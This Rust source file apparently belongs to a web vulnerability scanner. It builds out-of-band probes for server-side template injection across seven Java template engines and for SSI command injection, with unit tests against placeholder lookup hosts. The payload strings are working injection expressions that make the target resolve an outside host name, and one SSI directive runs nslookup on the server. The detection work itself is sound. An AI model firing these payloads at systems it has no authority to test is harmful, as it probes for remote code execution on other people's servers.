//! Template and server-side include injection that shows only as a call to an
//! outside server (#2223): an expression looks up a name of the Collaborator
//! server. It finds a template rendered later, or somewhere whose output never
//! comes back. No payload writes on the server or reads anything from it.

use super::callout::{Callout, call_out};
use super::*;

/// The Collaborator slot of each engine, how a report calls it, and its
/// expression, with `HOST` for the name to look up.
const ENGINES: [(&str, &str, &str); 7] = [
    (
        "tpljel",
        "Java Expression Language",
        r#"#{"".getClass().forName("java.net.InetAddress").getMethod("getByName","".getClass()).invoke(null,"HOST")}"#,
    ),
    (
        "tplspel",
        "Spring Expression Language",
        "${T(java.net.InetAddress).getByName('HOST')}",
    ),
    (
        "tplspelh",
        "Spring Expression Language",
        "#{T(java.net.InetAddress).getByName('HOST')}",
    ),
    (
        "tplognl",
        "OGNL",
        "%{(new java.net.URL('http://HOST')).hashCode()}",
    ),
    (
        "tplfm",
        "FreeMarker",
        r#"${"freemarker.template.utility.ObjectConstructor"?new()("java.net.InetSocketAddress","HOST",80)}"#,
    ),
    // Velocity calls methods on a reference, not on a literal.
    (
        "tplvm",
        "Velocity",
        r##"#set($a="")#set($x=$a.getClass().forName("java.net.InetAddress").getMethod("getByName",$a.getClass()).invoke(null,"HOST"))"##,
    ),
    // Thymeleaf refuses classes in a view name; in a template it runs them.
    (
        "tplth",
        "Thymeleaf",
        r#"<i th:with="found=${T(java.net.InetAddress).getAllByName('HOST')}"></i>"#,
    ),
];

/// The slot of the include that runs a command.
pub(super) const SSI_SLOT: &str = "ssicmd";

/// The slots of insertion point `idx`, one per engine.
pub(super) fn slots(idx: usize) -> impl Iterator<Item = String> {
    (ENGINES.iter()).map(move |(slot, ..)| format!("#{idx}:{slot}"))
}

/// Send each engine's expression from insertion point `pt`.
pub(super) fn probe_templates(cx: &ScanCtx, st: &mut ScanState, pt: &mut PointRun) {
    let value = pt.ip.decoded_value();
    for (slot, engine, expression) in ENGINES {
        let detail = format!(
            "The value is run as a {engine} expression: the server looked up the Collaborator server's name, which it does when the injected expression is evaluated. An expression that can reach Java classes can usually run commands on the server. Do not build templates or expressions from input."
        );
        let callout = Callout {
            slot,
            proof: "DNS",
            issue: "Server-side template injection",
            detail: &detail,
        };
        call_out(cx, st, pt, callout, |host| {
            format!("{value}{}", expression.replace("HOST", host))
        });
    }
}

/// Send an include that runs `nslookup`; only its CNAME lookup proves it.
pub(super) fn probe_include(cx: &ScanCtx, st: &mut ScanState, pt: &mut PointRun) {
    let value = pt.ip.decoded_value();
    let callout = Callout {
        slot: SSI_SLOT,
        proof: "CNAME",
        issue: "SSI injection",
        detail: "The server ran the command of an injected Server-Side Include directive: it made the lookup that only that command makes. An attacker can run commands on the server. Turn off the exec directive and do not include input in pages the server parses.",
    };
    call_out(cx, st, pt, callout, |host| {
        format!("{value}<!--#exec cmd=\"nslookup -q=cname {host}\" -->")
    });
}

#[cfg(test)]
mod tests {
    use super::super::callout::lab;

    #[test]
    fn each_template_engine_is_asked_to_call() {
        let (shared, sent) = lab::scan(&["active.server-side-template-injection"], "tpl", "q=a");
        assert_eq!(sent.len(), 7, "{sent:?}");
        for (n, part) in [
            r#".invoke(null,"tok0.oast.test")}"#,
            "q=a${T(java.net.InetAddress).getByName('tok1.oast.test')}",
            "q=a#{T(java.net.InetAddress).getByName('tok2.oast.test')}",
            "%{(new java.net.URL('http://tok3.oast.test')).hashCode()}",
            r#"?new()("java.net.InetSocketAddress","tok4.oast.test",80)"#,
            r#"invoke(null,"tok5.oast.test"))"#,
            r#"<i th:with="found=${T(java.net.InetAddress).getAllByName('tok6.oast.test')}"></i>"#,
        ]
        .into_iter()
        .enumerate()
        {
            assert!(sent[n].contains(part), "{}", sent[n]);
        }
        let found = shared
            .oob
            .match_interactions(&[super::super::named_vuln_tests::lookup("tok4")]);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name, "Server-side template injection");
        assert!(
            found[0].detail.contains("FreeMarker"),
            "{}",
            found[0].detail
        );
    }

    #[test]
    fn an_include_is_proved_only_by_the_lookup_of_its_command() {
        let (shared, sent) = lab::scan(&["active.ssi-injection"], "ssi", "q=a");
        assert_eq!(sent.len(), 1, "{sent:?}");
        assert!(
            sent[0].contains(r#"<!--#exec cmd="nslookup -q=cname tok0.oast.test" -->"#),
            "{}",
            sent[0]
        );
        // An address lookup is something reading the name, not the command.
        let found = shared
            .oob
            .match_interactions(&[super::super::named_vuln_tests::lookup("tok0")]);
        assert_eq!(found[0].name, "External service interaction (DNS)");
        let mut cname = super::super::named_vuln_tests::lookup("tok0");
        if let webprobe_collab::collaborator::InteractionDetail::Dns(dns) = &mut cname.detail {
            dns.qtype = 5;
        }
        let found = shared.oob.match_interactions(&[cname]);
        assert_eq!(found[0].name, "SSI injection");
    }
}
